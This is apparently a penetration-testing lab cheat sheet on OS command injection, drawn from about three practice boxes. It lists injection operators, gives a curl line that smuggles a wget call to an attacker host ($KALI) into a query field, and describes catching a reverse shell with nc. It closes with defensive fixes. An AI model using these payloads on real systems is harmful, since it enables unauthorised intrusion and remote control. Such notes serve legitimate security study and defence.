# Command Injection

User input reaching an OS command (or a library that shells out) → direct execution.
~3 boxes — a config panel, a PDF endpoint, a monitoring tool.

## Inject

```bash
; id            | id            `id`           $(id)
%0a id          # newline, when the field strips ; and |
```

More operator, encoding and filter-bypass variants:
[PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection).

Aim at the **exact backend endpoint** that invokes the command, not the site root — on one
box the homepage was static frontend and the bug lived on the generation endpoint (`/pdf`).

## Verify out-of-band, then shell

```bash
# confirm execution before going loud:
curl "http://$TARGET/gen?name=;wget+http://$KALI/ping"
# then a revshell from revshells.com, caught with rlwrap -r nc -nlvp $PORT
```

Library-level injection counts — fingerprint the components a feature uses (e.g. the PDF
toolkit), not just the app.

## Root cause & fix

Unsanitised input concatenated into a shell command, or a library that shells out unsafely.

**Fix (blue team):** don't shell out — use native APIs; if unavoidable, exec-style array
calls (no shell) with an allow-list, never string concatenation; drop privileges + sandbox;
patch vulnerable libs; alert on child processes from web accounts.
